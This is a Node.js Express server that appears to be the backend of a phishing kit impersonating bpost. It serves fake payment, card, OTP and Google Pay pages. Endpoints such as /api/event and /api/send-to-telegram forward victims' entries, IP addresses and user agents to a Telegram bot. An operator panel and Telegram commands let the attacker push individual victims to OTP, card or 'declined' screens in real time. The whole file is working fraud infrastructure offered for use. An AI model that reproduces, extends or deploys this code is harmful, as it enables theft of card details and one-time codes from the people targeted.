'use strict';
require('dotenv').config();
const express = require('express');
const path = require('path');
const fs = require('fs');

const store = require('./lib/store');
const auth = require('./lib/auth');
const tg = require('./lib/tg');
const views = require('./lib/views');

const app = express();
const PORT = Number(process.env.PORT) || 3000;
const PUB = path.join(__dirname, 'public');

const ACTIONS = {
  HOLD: '@hold', CLOSE: '@close', TAB: '@tab',
  PAY: 'payment.html', GPAY: 'gpay.html', GPAY2: 'gpay.html#s2', PROC: 'processing.html', LOAD: 'loading.html', INDEX: 'index.html',
  OTP: 'payment.html#s2', CC: 'payment.html#s3', APP: 'payment.html#s5',
  REFUSED: 'refused.html', SITE: '@site'
};

function resolveTarget(action, custom) {
  if (!action) return '';
  if (action === 'SITE') return store.globals().site || '';
  if (action === 'CUSTOM') return store.cleanUrl(custom);
  return ACTIONS[action] || '';
}

function pageList() {
  var out = [];
  var files = [];
  try { files = fs.readdirSync(PUB); } catch (e) { files = []; }
  files.filter(function (f) { return /\.html$/i.test(f) && f !== 'refused.html' && f !== 'loading.html'; })
    .sort().forEach(function (name) {
      var title = '';
      try {
        var txt = fs.readFileSync(path.join(PUB, name), 'utf8');
        var m = /<title>([^<]{0,110})<\/title>/i.exec(txt);
        if (m) title = m[1].trim();
      } catch (e) {}
      var st = store.page(name);
      out.push({ name: name, title: title, enabled: st.enabled, target: st.target, delay: st.delay, hits: st.hits });
    });
  return out;
}

function redirect(res, where) {
  res.status(302);
  res.set('Cache-Control', 'no-store');
  res.set('Location', where);
  res.end();
}

function need(req, res, next) {
  if (auth.isAuthed(req)) return next();
  redirect(res, '/panel');
}

function pageOutput(res) { res.set('Content-Security-Policy', views.PANEL_CSP); res.set('Cache-Control', 'no-store'); }

app.disable('x-powered-by');
app.use(express.json({ limit: '64kb' }));
app.use(express.urlencoded({ extended: false }));
app.use(function (req, res, next) { store.sync().then(function () { next(); }).catch(function () { next(); }); });
store.loadVisits();

app.post('/admin/login', function (req, res) {
  var next = String((req.body && req.body.next) || 'panel').replace(/[^a-z]/gi, '') || 'panel';
  if (next !== 'admin') next = 'panel';
  if (auth.tooMany(req)) return res.status(429).send(views.loginPage(next, 'Trop d essais. Reessaie dans 10 minutes.'));
  if (!auth.check(req.body && req.body.password)) {
    auth.fail(req);
    return res.status(401).send(views.loginPage(next, 'Mot de passe incorrect.'));
  }
  auth.relax(req);
  res.set('Set-Cookie', auth.cookie());
  redirect(res, '/' + next);
});

function logout(req, res) {
  res.set('Set-Cookie', auth.clearCookie());
  redirect(res, '/admin');
}
app.get('/admin/logout', logout);
app.get('/panel/logout', logout);

app.get('/panel', function (req, res) {
  if (!auth.isAuthed(req)) return res.status(200).send(views.loginPage('panel', ''));
  pageOutput(res);
  res.send(views.panelPage({}));
});

app.get('/admin', function (req, res) {
  if (!auth.isAuthed(req)) return res.status(200).send(views.loginPage('admin', ''));
  var c = store.globals();
  pageOutput(res);
  res.send(views.adminPage({ pages: pageList(), cfg: c, links: c.links, tg: store.tgGet(), flash: String(req.query.flash || ''), err: String(req.query.err || '') }));
});

app.post('/admin/settings', need, function (req, res) {
  var b = req.body || {};
  store.setGlobals({ site: b.site, fallback: b.fallback, notify: Boolean(b.notify), forceDeclined: Boolean(b.forceDeclined), holdOnInput: Boolean(b.holdOnInput) });
  redirect(res, '/admin');
});

app.post('/admin/page/:name', need, function (req, res) {
  var name = decodeURIComponent(req.params.name);
  if (!/^[A-Za-z0-9._\-]+\.html$/.test(name)) return res.status(400).json({ ok: false, error: 'Page inconnue' });
  var fields = req.body || {};
  try {
    var saved = store.setPage(name, { enabled: fields.enabled, target: fields.target, delay: fields.delay });
    res.json({ ok: true, page: saved });
  } catch (e) { res.status(400).json({ ok: false, error: e.message }); }
});

app.post('/admin/link', need, function (req, res) {
  var b = req.body || {};
  try { res.json({ ok: true, slug: store.addLink(b.slug, String(b.page || ''), String(b.url || '')) }); }
  catch (e) { res.status(400).json({ ok: false, error: e.message }); }
});

app.post('/admin/link/delete', need, function (req, res) {
  try { store.delLink(String((req.body || {}).slug || '')); res.json({ ok: true }); }
  catch (e) { res.status(400).json({ ok: false, error: e.message }); }
});

function sameOrigin(req) {
  var o = req.get('origin');
  if (!o) return true;
  try { return new URL(o).host === req.get('host'); } catch (e) { return false; }
}

app.post('/api/remote/hit', async function (req, res) {
  if (!sameOrigin(req)) return res.status(403).json({ ok: false });
  var b = req.body || {};
  var id = String(b.id || '');
  if (!/^[A-Za-z0-9_-]{4,24}$/.test(id)) return res.status(400).json({ ok: false });
  var v = store.touch(id, b, req);
  await store.pushThrottled(700);
  res.set('Cache-Control', 'no-store');
  res.json({ ok: true, seq: v.seq, target: v.target || '' });
});

app.post('/api/event', async function (req, res) {
  var b = req.body || {};
  var event = String(b.event || 'event').slice(0, 40);
  var d = b.data && typeof b.data === "object" ? b.data : {};
  var lines = [];
  lines.push(tg.esc(String(b.step || '')) + ' - ' + tg.esc(event));
  Object.keys(d).forEach(function (k) {
    var v = d[k];
    if (v === null || v === undefined || v === "") return;
    lines.push(tg.esc(k) + ': ' + tg.esc(typeof v === 'object' ? JSON.stringify(v) : v));
  });
  lines.push('ip: ' + tg.esc(auth.ip(req)));
  lines.push('ua: ' + tg.esc(String(req.headers['user-agent'] || '').slice(0, 120)));
  var r = await tg.notify(lines.join(String.fromCharCode(10)));
  res.json({ ok: Boolean(r && r.ok), error: (r && r.error) || undefined });
});
app.get('/api/panel/visits', function (req, res) {
  if (!auth.isAuthed(req)) return res.status(401).json({ ok: false });
  store.prune();
  res.set('Cache-Control', 'no-store');
  res.json({ ok: true, now: Date.now(), visits: store.list() });
});

app.get('/api/panel/poll', function (req, res) {
  if (!auth.isAuthed(req)) return res.status(401).json({ ok: false });
  store.prune();
  var r = store.rev();
  res.set('Cache-Control', 'no-store');
  if (req.query.rev && String(req.query.rev) === String(r)) return res.json({ ok: true, unchanged: true, rev: r, seq: r, now: Date.now() });
  res.json({ ok: true, rev: r, seq: r, now: Date.now(), visits: store.list() });
});
app.post('/api/panel/set', need, async function (req, res) {
  var b = req.body || {};
  if (b.all) {
    var target = resolveTarget(b.action, b.target);
    if (!target) return res.status(400).json({ ok: false, error: 'Cible inconnue' });
    var changed = 0;
    store.list().forEach(function (v) { if (store.setAction(v.id, b.action, target)) changed += 1; });
    await store.pushNow();
    return res.json({ ok: true, changed: changed });
  }
  var v = store.get(b.id);
  if (!v) return res.status(404).json({ ok: false, error: 'Visiteur inconnu' });
  var t = resolveTarget(b.action, b.target);
  if (!t) return res.status(400).json({ ok: false, error: 'Cible inconnue' });
  store.setAction(v.id, b.action, t);
  await store.pushNow();
  res.json({ ok: true, changed: 1 });
});

app.post('/api/panel/clear', need, function (req, res) {
  var b = req.body || {};
  store.clear(b.all ? '' : b.id);
  res.json({ ok: true });
});

app.get('/api/config', function (req, res) {
  var c = store.globals();
  var pages = {};
  pageList().forEach(function (p) { pages[p.name] = { enabled: p.enabled, target: p.target, delay: p.delay }; });
  res.set('Cache-Control', 'no-store');
  res.json({ fallback: c.fallback, pages: pages, forceDeclined: c.forceDeclined, holdOnInput: c.holdOnInput !== false, declined: 'refused.html' });
});

app.get('/r/:slug', function (req, res) {
  var l = store.globals().links[req.params.slug];
  if (!l) return res.status(404).send('Lien inconnu');
  redirect(res, l.url || ('/' + (l.page || 'index.html')));
});

app.get('/api/ping', function (req, res) {
  var missing = ['index.html', 'payment.html', 'app.js', 'assets/js/payment.js'].filter(function (f) {
    return !fs.existsSync(path.join(PUB, f));
  });
  var t = store.tgGet();
  res.json({ pong: true, node: process.version, vercel: Boolean(process.env.VERCEL), pages: pageList().length, visits: store.list().length, assetsOk: missing.length === 0, missingAssets: missing, dataDir: store.dataDir(), dataWritable: store.dataWritable(), tgToken: Boolean(t.botToken), tgChat: Boolean(t.chatId), secretMode: auth.secretMode() });
});

async function onCallback(q) {
  var parts = String(q.data || '').split(':');
  var id = parts[1] || '';
  var action = parts[2] || '';
  var v = store.get(id);
  if (!v) { await tg.answer(q.id, 'Visiteur expire'); return; }
  var t = resolveTarget(action, '');
  if (!t) { await tg.answer(q.id, 'Action inconnue'); return; }
  store.setAction(id, action, t);
  await tg.answer(q.id, 'Envoye: ' + t);
  if (q.message) {
    var txt = String(q.message.text || '') + '\n\nvers ' + tg.esc(t);
    await tg.edit(q.message.chat.id, q.message.message_id, txt, tg.kb(id, action));
  }
}

async function onMessage(m) {
  var chatId = String(m.chat.id);
  var text = String(m.text || '').trim();
  if (!text) return;
  if (!auth.isAdminChat(chatId)) return tg.send('Chat non autorise: ' + tg.esc(chatId));
  var argv = text.split(/\s+/);
  var cmd = argv[0].toLowerCase().replace(/^\//, '').split('@')[0];
  var arg = argv[1] || '';
  var val = argv.slice(2).join(' ');
  var c = store.globals();

  if (cmd === 'start' || cmd === 'help') {
    return tg.send('Commandes:\n/status\n/pages\n/on index.html\n/off payment.html\n/target payment.html https://cible\n/site URL\n/link payment.html\n/hold [id]\n/close [id]');
  }
  if (cmd === 'status') {
    var on = store.list().filter(function (v) { return Date.now() - v.last < 15000; }).length;
    return tg.send('En ligne: ' + on + '\nSuivis: ' + store.list().length + '\nSite: ' + tg.esc(c.site) + '\nRepli: ' + tg.esc(c.fallback));
  }
  if (cmd === 'pages') {
    var lines = pageList().map(function (p) {
      return (p.enabled ? '[ON] ' : '[OFF] ') + p.name + ' vers ' + (p.target || '-') + ' (' + p.hits + ' hits)';
    });
    return tg.send('Pages:\n' + tg.esc(lines.join('\n')));
  }
  if (cmd === 'on' || cmd === 'off') {
    if (!arg) return tg.send('Precise une page');
    store.setPage(arg, { enabled: cmd === 'on' });
    return tg.send(arg + ' est ' + (cmd === 'on' ? 'LIVE' : 'OFF'));
  }
  if (cmd === 'target') {
    if (!arg || !val) return tg.send('Usage: /target page URL');
    store.setPage(arg, { target: val });
    return tg.send('Cible de ' + arg + ': ' + tg.esc(val));
  }
  if (cmd === 'site') {
    var u = store.cleanUrl(val || arg);
    if (!u) return tg.send('URL invalide');
    store.setGlobals({ site: u });
    return tg.send('Site: ' + tg.esc(u));
  }
  if (cmd === 'link') {
    if (!arg) return tg.send('Usage: /link page [slug]');
    try { return tg.send('Lien: ' + tg.esc('/r/' + store.addLink(val, arg))); }
    catch (e) { return tg.send('Erreur: ' + tg.esc(e.message)); }
  }
  if (cmd === 'hold' || cmd === 'close') {
    if (!arg) return tg.send('Precise un id');
    var t = resolveTarget(cmd.toUpperCase(), '');
    store.setAction(arg.replace(/^#/, ''), cmd.toUpperCase(), t);
    return tg.send('OK');
  }
  return tg.send('Commande inconnue. /help');
}

app.post('/api/telegram', function (req, res) {
  var sec = process.env.TELEGRAM_WEBHOOK_SECRET || '';
  if (sec && req.get('x-telegram-bot-api-secret-token') !== sec) return res.status(401).end();
  res.json({ ok: true });
  var u = req.body || {};
  var job = u.callback_query ? onCallback(u.callback_query) : (u.message ? onMessage(u.message) : Promise.resolve());
  job.catch(function (e) { console.error('telegram:', e.message); });
});

app.post('/admin/telegram', need, function (req, res) {
  var b = req.body || {};
  store.tgSet({ botToken: String(b.botToken || ''), chatId: String(b.chatId || ''), webhookUrl: String(b.webhookUrl || '') });
  redirect(res, '/admin?flash=' + encodeURIComponent('Configuration Telegram enregistree'));
});

app.post('/admin/telegram/test', need, async function (req, res) {
  var r = await tg.send('Test depuis le panneau bpost.');
  if (r && r.ok) return redirect(res, '/admin?flash=' + encodeURIComponent('Message de test envoye'));
  redirect(res, '/admin?err=' + encodeURIComponent('Echec envoi: ' + ((r && r.error) || 'inconnu')));
});

app.post('/admin/telegram/webhook', need, async function (req, res) {
  var on = String((req.body || {}).action || '') === 'on';
  var url = store.tgGet().webhookUrl;
  if (on && !url) return redirect(res, '/admin?err=' + encodeURIComponent('Renseigne une URL publique de webhook'));
  var r = on
    ? await tg.api('setWebhook', { url: url.replace(/\/$/, '') + '/api/telegram', secret_token: process.env.TELEGRAM_WEBHOOK_SECRET || undefined })
    : await tg.api('deleteWebhook', {});
  if (r && r.ok) return redirect(res, '/admin?flash=' + encodeURIComponent(on ? 'Webhook pose' : 'Webhook retire'));
  redirect(res, '/admin?err=' + encodeURIComponent('Echec webhook: ' + ((r && (r.error || r.description)) || 'inconnu')));
});

app.get(/\.html$/, function (req, res, next) {
  var name = req.path.replace(/^\//, '');
  if (name === 'refused.html' || name === 'loading.html') return next();
  var st = store.page(name);
  if (st.enabled) { store.hitPage(name); return next(); }
  var c = store.globals();
  var dest = '/' + (c.fallback || 'index.html');
  if (dest === req.path) return next();
  if (c.notify) tg.notify('Page ' + tg.esc(name) + ' desactivee, renvoi vers ' + tg.esc(dest)).catch(function () {});
  redirect(res, dest);
});

app.use(express.static(PUB, { extensions: ['html'] }));

app.post('/api/send-to-telegram', async function (req, res) {
  var code = String((req.body && req.body.code) || '');
  if (!/^\d{6}$/.test(code)) return res.status(400).json({ ok: false, error: 'Invalid code format' });
  var r = await tg.notify('Code saisi: ' + tg.esc(code));
  if (!r || !r.ok) return res.status(500).json({ ok: false, error: 'Telegram failed' });
  res.json({ ok: true });
});

setInterval(function () { store.prune(); }, 10000);

if (!process.env.VERCEL) app.listen(PORT, function () {
  console.log('Serveur  http://localhost:' + PORT);
  console.log('Panel    http://localhost:' + PORT + '/panel');
  console.log('Admin    http://localhost:' + PORT + '/admin');
  console.log('Mot de passe: ' + auth.password() + (process.env.ADMIN_PASSWORD ? ' (ADMIN_PASSWORD)' : ' (defaut)'));
  var hook = store.tgGet().webhookUrl;
  if (hook) {
    tg.api('setWebhook', { url: hook.replace(/\/$/, '') + '/api/telegram', secret_token: process.env.TELEGRAM_WEBHOOK_SECRET || undefined })
      .then(function (r) { console.log('Webhook:', r && r.ok ? 'pose' : 'echec'); });
  }
  });

module.exports = app;
